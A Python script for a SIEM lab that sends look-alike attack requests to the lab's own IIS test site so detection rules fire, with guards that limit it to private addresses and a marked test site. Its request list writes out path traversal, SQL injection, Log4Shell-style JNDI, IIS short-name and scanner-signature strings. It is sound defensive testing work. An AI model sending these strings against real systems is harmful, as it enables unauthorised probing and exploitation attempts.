#!/usr/bin/env python3
"""Send harmless look-alike requests to the lab's own IIS test site. Run on the SIEM while Install-VantageIISLab.ps1 is active.

usage: web-request-test.py TARGET_PRIVATE_IP
The requests contain only the text patterns that the rules look for. None carries a working exploit: there is no database,
no Java and no protected page on the test site, and nothing is read or changed. Every request has the user agent detection-test/1.0.
"""
import http.client
import ipaddress
import sys
import time

AGENT = {"User-Agent": "detection-test/1.0"}
REQUESTS = [  # text, path, extra headers, expected status (None: any)
    ("page compiles", "/default.aspx", {}, 200),
    ("page with fixed harmless commands", "/activity.aspx", {}, 200),
    ("path traversal text", "/default.aspx?file=..%2f..%2fdetection-test.txt", {}, None),
    ("SQL text", "/default.aspx?id=1%27%20or%201=1--", {}, None),
    ("Log4Shell-style text", "/default.aspx?q=%24%7Bjndi:ldap://example.invalid/detection-test%7D", {}, None),
    ("NemesIIS look-alike", "/.../.../aspnet_webadmin/detection-test", {}, None),
    ("cookieless look-alike", "/(X(DETECTIONTEST))/WebResource.axd", {}, None),
    ("short file name", "/DETECT~1.TXT", {}, 404),
    ("partial content", "/sample.txt", {"Range": "bytes=0-9"}, 206),
    ("Nessus name", "/default.aspx", {"User-Agent": "Nessus detection-test/1.0"}, 200),
    ("Nikto name", "/default.aspx", {"User-Agent": "Mozilla/5.00 (Nikto/2.1.5) (Evasions:None) (Test:detection-test)"}, 200),
    ("Nmap probe text", "/nice%20ports%2C/Tri%6Eity.txt%2ebak", {}, None),
] + [("scan", f"/detection-test/unknown-{i}.html", {}, 404) for i in range(25)]

def main():
    if len(sys.argv) != 2:
        raise SystemExit(__doc__)
    target = ipaddress.IPv4Address(sys.argv[1])
    if not any(target in ipaddress.ip_network(n) for n in ("10.0.0.0/8", "172.16.0.0/12", "192.168.0.0/16")):
        raise SystemExit("refusing: target must be a private lab address")
    first = http.client.HTTPConnection(str(target), 80, timeout=60)
    first.request("GET", "/sample.txt", headers=AGENT)
    if b"detection-test sample" not in first.getresponse().read():
        raise SystemExit("refusing: this is not the VANTAGE test site")
    print("start (UTC):", time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()))
    wrong, scan = 0, []
    for text, path, extra, expected in REQUESTS:
        connection = http.client.HTTPConnection(str(target), 80, timeout=60)
        connection.request("GET", path, headers={**AGENT, **extra})
        status = connection.getresponse().status
        connection.close()
        wrong += expected is not None and status != expected
        if text == "scan":
            scan.append(status)
        else:
            print(f"{text}: status {status}" + (f", expected {expected}" if expected not in (None, status) else ""))
    print(f"scan: {len(scan)} requests, {scan.count(404)} with status 404")
    print("PASS: all requests sent" if not wrong else f"FAILURE: {wrong} unexpected answers")
    raise SystemExit(1 if wrong else 0)

if __name__ == "__main__":
    main()
